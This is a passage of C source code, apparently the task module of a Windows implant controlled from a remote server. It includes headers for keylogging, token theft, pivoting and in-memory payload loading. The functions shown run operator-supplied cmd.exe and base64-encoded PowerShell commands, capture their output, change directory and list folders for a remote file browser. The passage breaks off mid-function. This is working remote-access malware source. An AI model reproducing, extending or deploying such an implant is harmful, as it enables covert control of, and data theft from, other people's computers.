#include "tasks.h"

#include "bof.h"
#include "dotnet.h"
#include "keylog.h"
#include "pic_api.h"
#include "pic_alloc.h"
#include "pic_fmt.h"
#include "pivot.h"
#include "token.h"
#include "util.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>
#include <tlhelp32.h>
#include <iphlpapi.h>
#include <lmcons.h>

/* ------------------------------------------------------------------ */
/* helpers                                                            */
/* ------------------------------------------------------------------ */

void task_result_free(task_result *r)
{
    if (!r) {
        return;
    }
    xfree(r->stdout_str);
    xfree(r->stderr_str);
    xfree(r->data);
    xfree(r->file_name);
    r->stdout_str = NULL;
    r->stderr_str = NULL;
    r->data = NULL;
    r->file_name = NULL;
    r->data_len = 0;
}

static task_result make_result(uint64_t task_id)
{
    task_result r;
    r.task_id = task_id;
    r.status = WIRE_RESULT_DONE;
    r.exit_code = -1;
    r.stdout_str = NULL;
    r.stderr_str = NULL;
    r.data = NULL;
    r.data_len = 0;
    r.file_name = NULL;
    return r;
}

static void result_fail(task_result *r, const char *fmt, ...)
{
    r->status = WIRE_RESULT_FAILED;
    char stack[512];
    va_list ap;
    va_start(ap, fmt);
    int n = pic_vsnprintf(stack, sizeof(stack), fmt, ap);
    va_end(ap);
    if (n < 0) {
        return;
    }
    if ((size_t)n < sizeof(stack)) {
        r->stderr_str = xstrdup(stack);
    } else {
        char *heap = xmalloc((size_t)n + 1);
        if (heap) {
            va_start(ap, fmt);
            pic_vsnprintf(heap, (size_t)n + 1, fmt, ap);
            va_end(ap);
            r->stderr_str = heap;
        }
    }
}

/* ------------------------------------------------------------------ */
/* process runner                                                     */
/* ------------------------------------------------------------------ */

/*
 * One reader-thread argument: drains a pipe read-end into a HEAP strbuf
 * until EOF. The thread's lifetime owns the argument AND the output
 * buffer: a timed-out join used to leave the thread reading dead stack
 * (the caller's strbuf and the arg both lived on run_captured's frame).
 * On join timeout the capture is orphaned (orphan = 1) and the thread
 * reclaims everything itself on exit - the caller only ever copies out
 * what it joined.
 */
typedef struct {
    HANDLE  h_read;
    strbuf *sb;              /* heap strbuf owned by this arg */
    int     truncated;
    int     orphan;          /* 1: thread reclaims on exit */
    volatile LONG lock;      /* guards sb/truncated against the snapshot */
} pipe_reader_arg;

static DWORD WINAPI pipe_reader_thread(LPVOID param)
{
    pipe_reader_arg *arg = (pipe_reader_arg *)param;
    char             buf[8192];

    for (;;) {
        DWORD got = 0;
        if (!api.ReadFile(arg->h_read, buf, sizeof(buf), &got, NULL) || got == 0) {
            break;
        }
        /* Lock: a timed-out join snapshots the capture concurrently. */
        while (InterlockedCompareExchange(&arg->lock, 1, 0) != 0) {
            api.Sleep(0);
        }
        if (arg->sb->len < IMPLANT_MAX_OUTPUT) {
            size_t room = IMPLANT_MAX_OUTPUT - arg->sb->len;
            size_t take = got < room ? got : room;
            sb_append(arg->sb, buf, take);
            if (take < got) {
                arg->truncated = 1;
            }
        } else {
            arg->truncated = 1;
        }
        InterlockedExchange(&arg->lock, 0);
    }
    if (arg->orphan) {
        /* Outlived the caller: reclaim the capture (the handle too -
         * nothing else references it once the slot is orphaned). */
        api.CloseHandle(arg->h_read);
        sb_free(arg->sb);
        xfree(arg->sb);
        xfree(arg);
    }
    return 0;
}

/*
 * Joins one reader thread and folds its capture into *dest. On join
 * timeout the thread is orphaned (it reclaims its own capture on exit);
 * the bytes captured so far are snapshotted under the capture lock so a
 * timeout still reports partial output. Returns 1 when the caller owns
 * arg->sb/arg (the thread exited or never ran), 0 when the orphaned
 * thread does.
 */
static int pipe_reader_join(HANDLE t, pipe_reader_arg *arg, strbuf *dest)
{
    if (t) {
        if (api.WaitForSingleObject(t, 5000) == WAIT_OBJECT_0) {
            api.CloseHandle(t);
        } else {
            /* Orphan: snapshot under the capture lock, then hand the
             * capture over to the thread's exit path. */
            while (InterlockedCompareExchange(&arg->lock, 1, 0) != 0) {
                api.Sleep(0);
            }
            if (arg->sb->len) {
                sb_append(dest, arg->sb->data, arg->sb->len);
            }
            if (arg->truncated) {
                sb_appendf(dest, "\n...[truncated]");
            }
            InterlockedExchange(&arg->lock, 0);
            arg->orphan = 1;
            api.CloseHandle(t);
            return 0;
        }
    }
    /* Thread exited (or never existed): the capture is complete. */
    if (arg->sb->len) {
        sb_append(dest, arg->sb->data, arg->sb->len);
    }
    if (arg->truncated) {
        sb_appendf(dest, "\n...[truncated]");
    }
    return 1;
}

/*
 * Runs a command line, capturing stdout and stderr separately.
 * app_name: lpApplicationName for CreateProcess (may be NULL when the
 * command line starts with the executable itself). run_status and the
 * prototype live in tasks.h (dotnet.c's subproc mode runs .NET exes
 * through this).
 */
int run_captured(const char *command_line, const char *app_name,
                 int oem_decode, strbuf *stdout_sb, strbuf *stderr_sb,
                 run_status *status)
{
    status->exit_code = -1;
    status->timed_out = 0;
    status->spawn_error = 0;
    /* OOM upstream can hand a NULL command line (sb_appendf failure);
     * strlen used to walk it. An empty line spawns the app alone. */
    if (!command_line) {
        command_line = "";
    }

    HANDLE out_read = NULL, out_write = NULL, err_read = NULL, err_write = NULL;
    SECURITY_ATTRIBUTES sa;
    sa.nLength = sizeof(sa);
    sa.lpSecurityDescriptor = NULL;
    sa.bInheritHandle = TRUE;

    if (!api.CreatePipe(&out_read, &out_write, &sa, 0) ||
        !api.SetHandleInformation(out_read, HANDLE_FLAG_INHERIT, 0) ||
        !api.CreatePipe(&err_read, &err_write, &sa, 0) ||
        !api.SetHandleInformation(err_read, HANDLE_FLAG_INHERIT, 0)) {
        if (out_read) api.CloseHandle(out_read);
        if (out_write) api.CloseHandle(out_write);
        if (err_read) api.CloseHandle(err_read);
        if (err_write) api.CloseHandle(err_write);
        status->spawn_error = api.GetLastError();
        return -1;
    }

    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdOutput = out_write;
    si.hStdError = err_write;
    si.hStdInput = api.GetStdHandle(STD_INPUT_HANDLE);

    /* The command line is heap-sized to the API's real cap (the old 4 KiB
     * stack buffer rejected long shell/PowerShell commands that
     * CreateProcessA accepts fine). */
    size_t cmdlen = strlen(command_line);
    if (cmdlen >= IMPLANT_MAX_CMDLINE) {
        api.CloseHandle(out_read); api.CloseHandle(out_write);
        api.CloseHandle(err_read); api.CloseHandle(err_write);
        status->spawn_error = ERROR_BAD_ARGUMENTS;
        return -1;
    }
    char *cmdline_buf = (char *)xmalloc(cmdlen + 1);
    if (!cmdline_buf) {
        api.CloseHandle(out_read); api.CloseHandle(out_write);
        api.CloseHandle(err_read); api.CloseHandle(err_write);
        status->spawn_error = ERROR_OUTOFMEMORY;
        return -1;
    }
    memcpy(cmdline_buf, command_line, cmdlen + 1);

    /* Job Object for the tree kill: a timeout used to TerminateProcess
     * the DIRECT child only - grandchildren survived, kept the pipe write
     * ends open and fed the reader-thread lifetime bug. With
     * KILL_ON_JOB_CLOSE, closing the job takes the whole tree down and
     * the pipes close deterministically. Assignment can fail on hosts
     * where the process is already in a job (pre-Win8 nesting rules):
     * the direct-child kill remains as the fallback. */
    HANDLE job = NULL;
    if (api.CreateJobObjectA && api.SetInformationJobObject &&
        api.AssignProcessToJobObject) {
        HANDLE j = api.CreateJobObjectA(NULL, NULL);
        if (j) {
            JOBOBJECT_EXTENDED_LIMIT_INFORMATION eli;
            memset(&eli, 0, sizeof(eli));
            eli.BasicLimitInformation.LimitFlags =
                JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE;
            if (api.SetInformationJobObject(j,
                                            JobObjectExtendedLimitInformation,
                                            &eli, sizeof(eli))) {
                job = j; /* assigned below, right after CreateProcess */
            } else {
                api.CloseHandle(j);
            }
        }
    }

    BOOL ok = api.CreateProcessA(app_name, cmdline_buf, NULL, NULL, TRUE,
                             0, NULL, NULL, &si, &pi);
    xfree(cmdline_buf);
    if (ok && job) {
        if (!api.AssignProcessToJobObject(job, pi.hProcess)) {
            /* Assignment failed (e.g. pre-Win8 nesting rules): the job
             * would kill nothing, so fall back to the direct kill. */
            api.CloseHandle(job);
            job = NULL;
        }
    }
    api.CloseHandle(out_write);
    api.CloseHandle(err_write);
    if (!ok) {
        api.CloseHandle(out_read);
        api.CloseHandle(err_read);
        if (job) api.CloseHandle(job);
        status->spawn_error = api.GetLastError();
        return -1;
    }

    /* Reader captures are heap-owned (thread lifetime), not stack. */
    strbuf *out_cap = xmalloc(sizeof(*out_cap));
    strbuf *err_cap = xmalloc(sizeof(*err_cap));
    pipe_reader_arg *out_arg = xmalloc(sizeof(*out_arg));
    pipe_reader_arg *err_arg = xmalloc(sizeof(*err_arg));
    if (!out_cap || !err_cap || !out_arg || !err_arg) {
        /* xfree(NULL) is a no-op; the zeroed strbufs hold no buffer. */
        xfree(out_cap);
        xfree(err_cap);
        xfree(out_arg);
        xfree(err_arg);
        api.TerminateProcess(pi.hProcess, 1);
        if (job) {
            api.CloseHandle(job); /* kill-on-close takes the tree */
        } else {
            api.WaitForSingleObject(pi.hProcess, 5000);
        }
        api.CloseHandle(pi.hProcess);
        api.CloseHandle(pi.hThread);
        api.CloseHandle(out_read);
        api.CloseHandle(err_read);
        status->spawn_error = ERROR_OUTOFMEMORY;
        return -1;
    }
    sb_init(out_cap);
    sb_init(err_cap);
    *out_arg = (pipe_reader_arg){out_read, out_cap, 0, 0, 0};
    *err_arg = (pipe_reader_arg){err_read, err_cap, 0, 0, 0};
    HANDLE t_out = api.CreateThread(NULL, 0, pipe_reader_thread, out_arg, 0, NULL);
    HANDLE t_err = api.CreateThread(NULL, 0, pipe_reader_thread, err_arg, 0, NULL);

    DWORD wait = api.WaitForSingleObject(pi.hProcess, IMPLANT_TASK_TIMEOUT);
    if (wait == WAIT_TIMEOUT) {
        status->timed_out = 1;
        if (job) {
            api.CloseHandle(job); /* KILL_ON_JOB_CLOSE: whole tree down */
            job = NULL;
        } else {
            api.TerminateProcess(pi.hProcess, 1);
        }
        api.WaitForSingleObject(pi.hProcess, 5000);
    } else if (job) {
        api.CloseHandle(job); /* process exited: nothing left to kill */
        job = NULL;
    }

    /* Join the readers: with the tree dead the pipes close and they exit
     * on their own. A lagging thread is orphaned - it reclaims its own
     * capture (including the pipe read handle) - and the partial output
     * is snapshotted into the caller's buffers either way. */
    int out_owned = pipe_reader_join(t_out, out_arg, stdout_sb);
    int err_owned = pipe_reader_join(t_err, err_arg, stderr_sb);

    DWORD code = 0;
    if (api.GetExitCodeProcess(pi.hProcess, &code) && code != STILL_ACTIVE) {
        status->exit_code = (int)code;
    }
    api.CloseHandle(pi.hProcess);
    api.CloseHandle(pi.hThread);

    /* Only the OWNER closes the read handles: an orphaned reader already
     * closed its own (a second CloseHandle could hit a recycled value). */
    if (out_owned) {
        api.CloseHandle(out_read);
        sb_free(out_arg->sb);
        xfree(out_arg->sb);
        xfree(out_arg);
    }
    if (err_owned) {
        api.CloseHandle(err_read);
        sb_free(err_arg->sb);
        xfree(err_arg->sb);
        xfree(err_arg);
    }

    /* Decode OEM output for cmd.exe / powershell. */
    if (oem_decode) {
        oem_decode_strbuf(stdout_sb);
        oem_decode_strbuf(stderr_sb);
    }
    return 0;
}

/* ------------------------------------------------------------------ */
/* individual tasks                                                   */
/* ------------------------------------------------------------------ */

static void do_shell_like(const wire_task *task, size_t count,
                          const char *exe, int wrap_cmd, task_result *out)
{
    const char *command = wire_arg_path(task, count);
    if (!command || !*command) {
        result_fail(out, "missing 'command' argument");
        return;
    }

    strbuf cmdline;
    sb_init(&cmdline);
    if (wrap_cmd) {
        /* cmd.exe /d /s /c "<command>" - /s strips the outer quotes. */
        sb_appendf(&cmdline, "%s /d /s /c \"%s\"", exe, command);
    } else {
        /*
         * powershell: pass the command as -EncodedCommand (base64 of
         * UTF-16LE) so quoting/encoding never matters.
         */
        int wlen = api.MultiByteToWideChar(CP_UTF8, 0, command, -1, NULL, 0);
        if (wlen > 0) {
            wchar_t *wide = xmalloc((size_t)wlen * sizeof(wchar_t));
            if (wide) {
                if (api.MultiByteToWideChar(CP_UTF8, 0, command, -1, wide, wlen) > 0) {
                    size_t bytes = (size_t)(wlen - 1) * sizeof(wchar_t);
                    char *b64 = xmalloc(bytes / 3 * 4 + 5);
                    if (b64) {
                        b64_encode((const unsigned char *)wide, bytes, b64);
                        sb_appendf(&cmdline,
                                   "%s -NoProfile -NonInteractive -EncodedCommand %s",
                                   exe, b64);
                        xfree(b64);
                    }
                }
                xfree(wide);
            }
        }
        if (!cmdline.data) {
            /* Fallback: plain -Command (quoting may degrade). */
            sb_appendf(&cmdline, "%s -NoProfile -NonInteractive -Command %s",
                       exe, command);
        }
    }

    strbuf stdout_sb, stderr_sb;
    sb_init(&stdout_sb);
    sb_init(&stderr_sb);
    run_status st;
    int rc = run_captured(cmdline.data, NULL, 1, &stdout_sb, &stderr_sb, &st);
    sb_free(&cmdline);

    if (rc != 0) {
        result_fail(out, "spawn failed (error %lu)",
                    (unsigned long)st.spawn_error);
    } else {
        out->exit_code = st.timed_out ? -1 : st.exit_code;
        out->stdout_str = xstrdup(stdout_sb.data ? stdout_sb.data : "");
        out->stderr_str = xstrdup(stderr_sb.data ? stderr_sb.data : "");
    }
    sb_free(&stdout_sb);
    sb_free(&stderr_sb);
    if (rc == 0 && st.timed_out) {
        xfree(out->stderr_str);
        out->stderr_str = xstrdup("task killed after timeout");
    }
}

/* Appends one properly quoted argument to a command line (Windows rules:
 * a 2k-backslash run before a quote emits k backslashes and escapes the
 * quote; a 2k+1 run emits k backslashes and a LITERAL quote; backslash
 * runs anywhere else - including trailing, before the closing quote -
 * are doubled). The old loop consumed the run but tested the run's FIRST
 * character, so any backslash-before-quote fell into the raw-emit branch
 * and the quote leaked unescaped, splitting the argument. Exported via
 * tasks.h (dotnet.c's subproc mode builds its command line with it). */
void append_quoted_arg(strbuf *cmdline, const char *arg)
{
    sb_append(cmdline, " \"", 2);
    const char *p = arg;
    while (*p) {
        size_t back = 0;
        while (p[back] == '\\') {
            back++;
        }
        if (p[back] == '"') {
            /* k backslashes before a quote: emit 2k+1 backslashes +
             * the quote. The child's parser reads an odd run of 2n+1
             * backslashes before a quote as n literal backslashes + a
             * LITERAL quote (the quoted region stays open), so 2k+1
             * yields exactly k backslashes + the quote - the uniform
             * rule for every run length (k=0 is the classic \"). */
            for (size_t i = 0; i < back; i++) {
                sb_append(cmdline, "\\\\", 2); /* two backslashes */
            }
            sb_append(cmdline, "\\\"", 2); /* +1 backslash, then " */
            p += back + 1;
            continue;
        }
        if (back) {
            /* Literal run (not before a quote): emit as-is. A TRAILING
             * run is doubled - the closing quote must not swallow it
             * (2k backslashes before the closing quote read back as k
             * literals). */
            if (p[back] == '\0') {
                for (size_t i = 0; i < back; i++) {
                    sb_append(cmdline, "\\\\", 2);
                }
            } else {
                sb_append(cmdline, p, back);
            }
            p += back;
            continue;
        }
        sb_append(cmdline, p, 1);
        p++;
    }
    sb_append(cmdline, "\"", 1);
}

static void do_exec(const wire_task *task, size_t count, task_result *out)
{
    const char *path = wire_arg_path(task, count);
    if (!path || !*path) {
        result_fail(out, "missing 'path' argument");
        return;
    }

    /* Build a quoted command line: the executable path FIRST (argv[0] -
     * programs that inspect argv[0] must see it, exactly like spawn;
     * lpApplicationName alone does not put it on the command line),
     * then the args list. */
    strbuf cmdline;
    sb_init(&cmdline);
    append_quoted_arg(&cmdline, path);
    const wire_str *args_list = wire_args_list(task, count);
    for (size_t ai = 0; ai < count; ai++)
        append_quoted_arg(&cmdline, args_list[ai].data ? args_list[ai].data : "");

    strbuf stdout_sb, stderr_sb;
    sb_init(&stdout_sb);
    sb_init(&stderr_sb);
    run_status st;
    int rc = run_captured(cmdline.data ? cmdline.data : "", path, 0,
                          &stdout_sb, &stderr_sb, &st);

    if (rc != 0) {
        result_fail(out, "spawn failed (error %lu)",
                    (unsigned long)st.spawn_error);
    } else {
        out->exit_code = st.timed_out ? -1 : st.exit_code;
        out->stdout_str = xstrdup(stdout_sb.data ? stdout_sb.data : "");
        out->stderr_str = xstrdup(stderr_sb.data ? stderr_sb.data : "");
    }
    sb_free(&cmdline);
    sb_free(&stdout_sb);
    sb_free(&stderr_sb);
    if (st.timed_out) {
        xfree(out->stderr_str);
        out->stderr_str = xstrdup("task killed after timeout");
    }
}

static const char *attr_name(DWORD attrs)
{
    static const struct { DWORD flag; const char *name; } table[] = {
        {FILE_ATTRIBUTE_READONLY, "R"},
        {FILE_ATTRIBUTE_HIDDEN, "H"},
        {FILE_ATTRIBUTE_SYSTEM, "S"},
        {FILE_ATTRIBUTE_DIRECTORY, "D"},
        {FILE_ATTRIBUTE_ARCHIVE, "A"},
    };
    static char buf[8];
    size_t o = 0;
    for (size_t i = 0; i < sizeof(table) / sizeof(table[0]); i++) {
        if ((attrs & table[i].flag) && o + 1 < sizeof(buf)) {
            buf[o++] = table[i].name[0];
        }
    }
    buf[o] = '\0';
    return o ? buf : "-";
}

static void filetime_to_string(const FILETIME *ft, char *out, size_t cap)
{
    ULARGE_INTEGER uli;
    uli.LowPart = ft->dwLowDateTime;
    uli.HighPart = ft->dwHighDateTime;
    /* FILETIME: 100ns ticks since 1601-01-01; convert to Unix-ish display
     * via SystemTimeToFileTime-style math is overkill - use a simple
     * local-time conversion through the CRT. */
    SYSTEMTIME st;
    FILETIME local;
    if (api.FileTimeToLocalFileTime(ft, &local) &&
        api.FileTimeToSystemTime(&local, &st)) {
        /* SYSTEMTIME fields are WORDs; the 32-byte caller buffer holds the
         * worst-case 4-digit year format (snprintf truncates safely). */
        snprintf(out, cap, "%04d-%02d-%02d %02d:%02d:%02d",
                 (int)st.wYear & 0xFFFF, (int)st.wMonth & 0xFF,
                 (int)st.wDay & 0xFF, (int)st.wHour & 0xFF,
                 (int)st.wMinute & 0xFF, (int)st.wSecond & 0xFF);
    } else {
        snprintf(out, cap, "%llu", (unsigned long long)uli.QuadPart);
    }
    out[cap - 1] = '\0';
}

/*
 * Session working directory (changed by the `cd` task). Task paths that are
 * not absolute (drive-qualified, UNC or root-relative) resolve against it;
 * spawned children inherit the process directory, so `cd` steers shell/exec
 * sessions too.
 */
static char *resolve_session_path(const char *path)
{
    if (path[0] == '\\' || path[0] == '/' ||
        (path[1] == ':' &&
         (path[2] == '\\' || path[2] == '/' || path[2] == '\0'))) {
        return xstrdup(path);
    }
    char cwd[MAX_PATH];
    if (!api.GetCurrentDirectoryA(sizeof(cwd), cwd)) {
        strcpy(cwd, ".");
    }
    strbuf sb;
    sb_init(&sb);
    sb_appendf(&sb, "%s\\%s", cwd, path);
    return sb.data ? sb.data : xstrdup(path);
}

static void do_cd(const wire_task *task, size_t count, task_result *out)
{
    const char *path = wire_arg_path(task, count);
    if (path && *path) {
        char *full = resolve_session_path(path);
        if (!api.SetCurrentDirectoryA(full)) {
            result_fail(out, "cd '%s' failed (error %lu)", path,
                        (unsigned long)api.GetLastError());
        } else {
            char cwd[MAX_PATH];
            /* Check the return: on failure cwd is uninitialized and
             * xstrdup would scan past the stack buffer for a NUL. */
            if (api.GetCurrentDirectoryA(sizeof(cwd), cwd)) {
                out->exit_code = 0;
                out->stdout_str = xstrdup(cwd);
            } else {
                result_fail(out, "GetCurrentDirectory failed (error %lu)",
                            (unsigned long)api.GetLastError());
            }
        }
        xfree(full);
        return;
    }
    char cwd[MAX_PATH];
    if (api.GetCurrentDirectoryA(sizeof(cwd), cwd)) {
        out->exit_code = 0;
        out->stdout_str = xstrdup(cwd);
    } else {
        result_fail(out, "GetCurrentDirectory failed (error %lu)",
                    (unsigned long)api.GetLastError());
    }
}

/* Wide -> UTF-8 (xmalloc'd, NULL on failure). */
static char *wide_to_utf8(const wchar_t *wide)
{
    int n = api.WideCharToMultiByte(CP_UTF8, 0, wide, -1, NULL, 0, NULL, NULL);
    if (n <= 0) {
        return NULL;
    }
    char *out = xmalloc((size_t)n);
    if (!out) {
        return NULL;
    }
    if (api.WideCharToMultiByte(CP_UTF8, 0, wide, -1, out, n, NULL, NULL) == 0) {
        xfree(out);
        return NULL;
    }
    return out;
}

/* Entry cap shared by dir and enum_dir (a large folder must not produce
 * a multi-megabyte result that is later clipped or exhausts memory). */
#define ENUM_DIR_MAX_ENTRIES 4096

/*
 * dir: human-readable listing. Resolved and enumerated in WIDE (the ANSI
 * pass garbled non-ASCII names through the codepage, and its pattern
 * builder indexed the ORIGINAL path with the RESOLVED path's length -
 * for a relative path the resolved form (cwd + \ + path) is LONGER than
 * the input, so the check read past the wire string). Entry count is
 * capped like enum_dir's, with a truncation marker.
 */
static void do_dir(const wire_task *task, size_t count, task_result *out)
{
    const char *path = wire_arg_path(task, count);
    if (!path || !*path) {
        result_fail(out, "missing 'path' argument");
        return;
    }

    wchar_t wcwd[MAX_PATH];
    if (!api.GetCurrentDirectoryW(sizeof(wcwd) / sizeof(wcwd[0]), wcwd)) {
        wcwd[0] = L'\0'; /* relative paths then resolve against "" */
    }
    size_t clen = 0; /* manual scan: no wcslen CRT shim to pull in */
    if (wcwd[0]) {
        while (wcwd[clen]) {
            clen++;
        }
    }
    size_t plen = strlen(path); /* UTF-8 bytes: worst case 1 wchar each */
    wchar_t *wp = (wchar_t *)xmalloc((clen + plen + 4) * sizeof(wchar_t));
    if (!wp) {
        result_fail(out, "out of memory");
        return;
    }
    int absolute = path[0] == '\\' || path[0] == '/' ||
                   (path[1] == ':' &&
                    (path[2] == '\\' || path[2] == '/' || path[2] == '\0'));
    size_t o = 0;
    if (!absolute) {
        for (size_t i = 0; i < clen; i++) {
            wp[o++] = wcwd[i];
        }
        wp[o++] = L'\\';
    }
    int wpn = api.MultiByteToWideChar(CP_UTF8, 0, path, -1, wp + o,
                                      (int)(plen + 2));
    if (wpn <= 0) {
        xfree(wp);
        result_fail(out, "path is not valid UTF-8 (error %lu)",
                    (unsigned long)api.GetLastError());
        return;
    }
    o += (size_t)wpn - 1; /* the NUL MultiByteToWideChar wrote */
    /* Ensure a trailing separator so the pattern matches contents. */
    if (o == 0 || (wp[o - 1] != L'\\' && wp[o - 1] != L'/')) {
        wp[o++] = L'\\';
    }
    wp[o++] = L'*';
    wp[o] = L'\0';

    strbuf sb;
    sb_init(&sb);
    sb_appendf(&sb, "%-40s %12s  %-19s  %s\n", "Name", "Size", "Modified", "Attrs");

    WIN32_FIND_DATAW fd;
    HANDLE h = api.FindFirstFileW(wp, &fd);
    if (h == INVALID_HANDLE_VALUE) {
        result_fail(out, "FindFirstFile failed (error %lu)",
                    (unsigned long)api.GetLastError());
        sb_free(&sb);
        xfree(wp);
        return;
    }
    xfree(wp);
    int listed = 0;
    int truncated = 0;
    do {
        if (listed >= ENUM_DIR_MAX_ENTRIES) {
            truncated = 1;
            break;
        }
        char *name = wide_to_utf8(fd.cFileName);
        if (!name) {
            continue; /* unconvertible name: skip the row */
        }
        char mtime[32];
        filetime_to_string(&fd.ftLastWriteTime, mtime, sizeof(mtime));
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            sb_appendf(&sb, "%-40s %12s  %-19s  %s\n", name,
                       "<DIR>", mtime, attr_name(fd.dwFileAttributes));
        } else {
            unsigned long long size =
                ((unsigned long long)fd.nFileSizeHigh << 32) | fd.nFileSizeLow;
            sb_appendf(&sb, "%-40s %12llu  %-19s  %s\n", name, size,
                       mtime, attr_name(fd.dwFileAttributes));
        }
        xfree(name);
        listed++;
    } while (api.FindNextFileW(h, &fd));
    api.FindClose(h);
    if (truncated) {
        sb_appendf(&sb, "...[%d+ more entries truncated]\n", listed);
    }

    out->exit_code = 0;
    out->stdout_str = sb.data ? sb.data : xstrdup("");
    return; /* sb ownership transferred */
}

/*
 * enum_dir: structured listing for the client's file browser — one folder
 * per call, enumerated with the Windows API (FindFirstFileW, Unicode-safe
 * names), never a shell. stdout carries a JSON object:
 *
 *   {"path": "<absolute path that was listed>",
 *    "entries": [{"name": str, "is_dir": bool, "size": bytes,
 *                 "modified": "YYYY-MM-DD HH:MM:SS", "attrs": "RHS-DA"},
 *                ...],
 *    "truncated": bool?}   // present when the entry cap was hit
 *
 * Directories sort first, each group case-insensitively by name (the
 * Explorer order the browser shows). An empty/missing path lists the
 * session working directory; the resolved absolute path always comes back
 * in "path" so the client can name the root it never knew about.
 * (ENUM_DIR_MAX_ENTRIES / wide_to_utf8 live above do_dir: both listings
 * share them.)
 */

typedef struct {
    int is_dir;
    char *name; /* UTF-8, owned */
    long long size;
    char modified[24];
    char attrs[8];
} enum_entry;

/* Fallback for enum_entry_cmp when the msvcrt _stricmp slot is unresolved
 * (the CRT shim is optional on stripped hosts): case-folded byte compare,
 * consistent enough for qsort ordering. */
static int name_cmp_no_crt(const char *a, const char *b)
{
    while (*a && *b) {
        unsigned char ca = (unsigned char)*a, cb = (unsigned char)*b;
        if (ca >= 'A' && ca <= 'Z') ca += 32;
        if (cb >= 'A' && cb <= 'Z') cb += 32;
        if (ca != cb) return (int)ca - (int)cb;
        a++;
        b++;
    }
    return (int)(unsigned char)*a - (int)(unsigned char)*b;
}

static int enum_entry_cmp(const void *a, const void *b)
{
    const enum_entry *ea = a;
    const enum_entry *eb = b;
    if (ea->is_dir != eb->is_dir) {
        return eb->is_dir - ea->is_dir; /* directories first */
    }
    if (api.stricmp) {
        return api.stricmp(ea->name, eb->name);
    }
    return name_cmp_no_crt(ea->name, eb->name);
}

/* Minimal JSON escaping onto a strbuf; OR of append failures. */
static int json_puts_sb(strbuf *sb, const char *s)
{
    int oom = 0;
    oom |= sb_append(sb, "\"", 1);
    for (const unsigned char *p = (const unsigned char *)s; *p; p++) {
        if (*p == '"') {
            oom |= sb_append(sb, "\\\"", 2);
        } else if (*p == '\\') {
            oom |= sb_append(sb, "\\\\", 2);
        } else if (*p == '\b') {
            oom |= sb_append(sb, "\\b", 2);
        } else if (*p == '\f') {
            oom |= sb_append(sb, "\\f", 2);
        } else if (*p == '\n') {
            oom |= sb_append(sb, "\\n", 2);
        } else if (*p == '\r') {
            oom |= sb_append(sb, "\\r", 2);
        } else if (*p == '\t') {
            oom |= sb_append(sb, "\\t", 2);
        } else if (*p < 0x20) {
            oom |= sb_appendf(sb, "\\u%04x", (unsigned)*p);
        } else {
            oom |= sb_append(sb, p, 1);
        }
    }
    oom |= sb_append(sb, "\"", 1);
    return oom;
}

static int sb_lit(strbuf *sb, const char *s)
{
    return sb_append(sb, s, strlen(s));
}

static void do_enum_dir(const wire_task *task, size_t count, task_result *out)
{
    const char *path = wire_arg_path(task, count);
    /* base is heap-sized from the ACTUAL resolved path (UTF-8 from here
     * on): the old fixed MAX_PATH+8 buffer silently truncated longer
     * paths, so a long or multibyte cwd listed the wrong directory. */
    strbuf base;
    sb_init(&base);
    if (path && *path) {
        char *resolved = resolve_session_path(path);
        if (!resolved) {
            result_fail(out, "out of memory");
            return;
        }
        sb_append(&base, resolved, strlen(resolved));
        xfree(resolved);
    } else {
        wchar_t wcwd[MAX_PATH];
        if (!api.GetCurrentDirectoryW(sizeof(wcwd) / sizeof(wcwd[0]), wcwd)) {
            result_fail(out, "GetCurrentDirectory failed (error %lu)",
                        (unsigned long)api.GetLastError());
            return;
        }
        int n = api.WideCharToMultiByte(CP_UTF8, 0, wcwd, -1, NULL, 0,
                                        NULL, NULL);
        if (n <= 0) {
            result_fail(out, "WideCharToMultiByte failed (error %lu)",
                        (unsigned long)api.GetLastError());
            return;
        }
        char *u = (char *)xmalloc((size_t)n);
        if (!u ||
            api.WideCharToMultiByte(CP_UTF8, 0, wcwd, -1, u, n, NULL,
                                    NULL) <= 0) {
            xfree(u);
            result_fail(out, "WideCharToMultiByte failed (error %lu)",
                        (unsigned long)api.GetLastError());
            return;
        }
        sb_append(&base, u, (size_t)n - 1); /* the NUL is not content */
        xfree(u);
    }

    /* Wildcard over the folder's contents (trailing separator optional).
     * Heap-sized like base: the fixed buffers truncated long paths. */
    size_t plen = base.len;
    char *pattern = (char *)xmalloc(plen + 4);
    if (!pattern) {
        sb_free(&base);
        result_fail(out, "out of memory");
        return;
    }
    if (plen) {
        memcpy(pattern, base.data, plen);
    }
    size_t po = plen;
    if (plen == 0) {
        pattern[po++] = '*';
    } else if (pattern[plen - 1] == '\\' || pattern[plen - 1] == '/') {
        pattern[po++] = '*';
    } else {
        pattern[po++] = '\\';
        pattern[po++] = '*';
    }
    pattern[po] = '\0';
    wchar_t *wpattern = (wchar_t *)xmalloc((po + 2) * sizeof(wchar_t));
    if (!wpattern ||
        api.MultiByteToWideChar(CP_UTF8, 0, pattern, -1, wpattern,
                                (int)(po + 2)) == 0) {
        xfree(pattern);
        xfree(wpattern);
        sb_free(&base);
        result_fail(out, "MultiByteToWideChar failed (error %lu)",
                    (unsigned long)api.GetLastError());
        return;
    }
    xfree(pattern);

    enum_entry *entries =
        xcalloc(ENUM_DIR_MAX_ENTRIES, sizeof(*entries));
    if (!entries) {
        xfree(wpattern);
        sb_free(&base);
        result_fail(out, "out of memory");
        return;
    }
    int found = 0;
    int truncated = 0;
    WIN32_FIND_DATAW fd;
    HANDLE h = api.FindFirstFileW(wpattern, &fd);
    if (h == INVALID_HANDLE_VALUE) {
        xfree(entries);
        xfree(wpattern);
        sb_free(&base);
        result_fail(out, "FindFirstFileW failed (error %lu)",
                    (unsigned long)api.GetLastError());
        return;
    }
    do {
        if (fd.cFileName[0] == L'.' &&
            (fd.cFileName[1] == L'\0' ||
             (fd.cFileName[1] == L'.' && fd.cFileName[2] == L'\0'))) {
            continue; /* "." / ".." never appear with \* but be safe */
        }
        if (found >= ENUM_DIR_MAX_ENTRIES) {
            truncated = 1;
            break;
        }
        char *name = wide_to_utf8(fd.cFileName);
        if (!name) {
            continue;
        }
        enum_entry *e = &entries[found];
        e->is_dir = (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) ? 1 : 0;
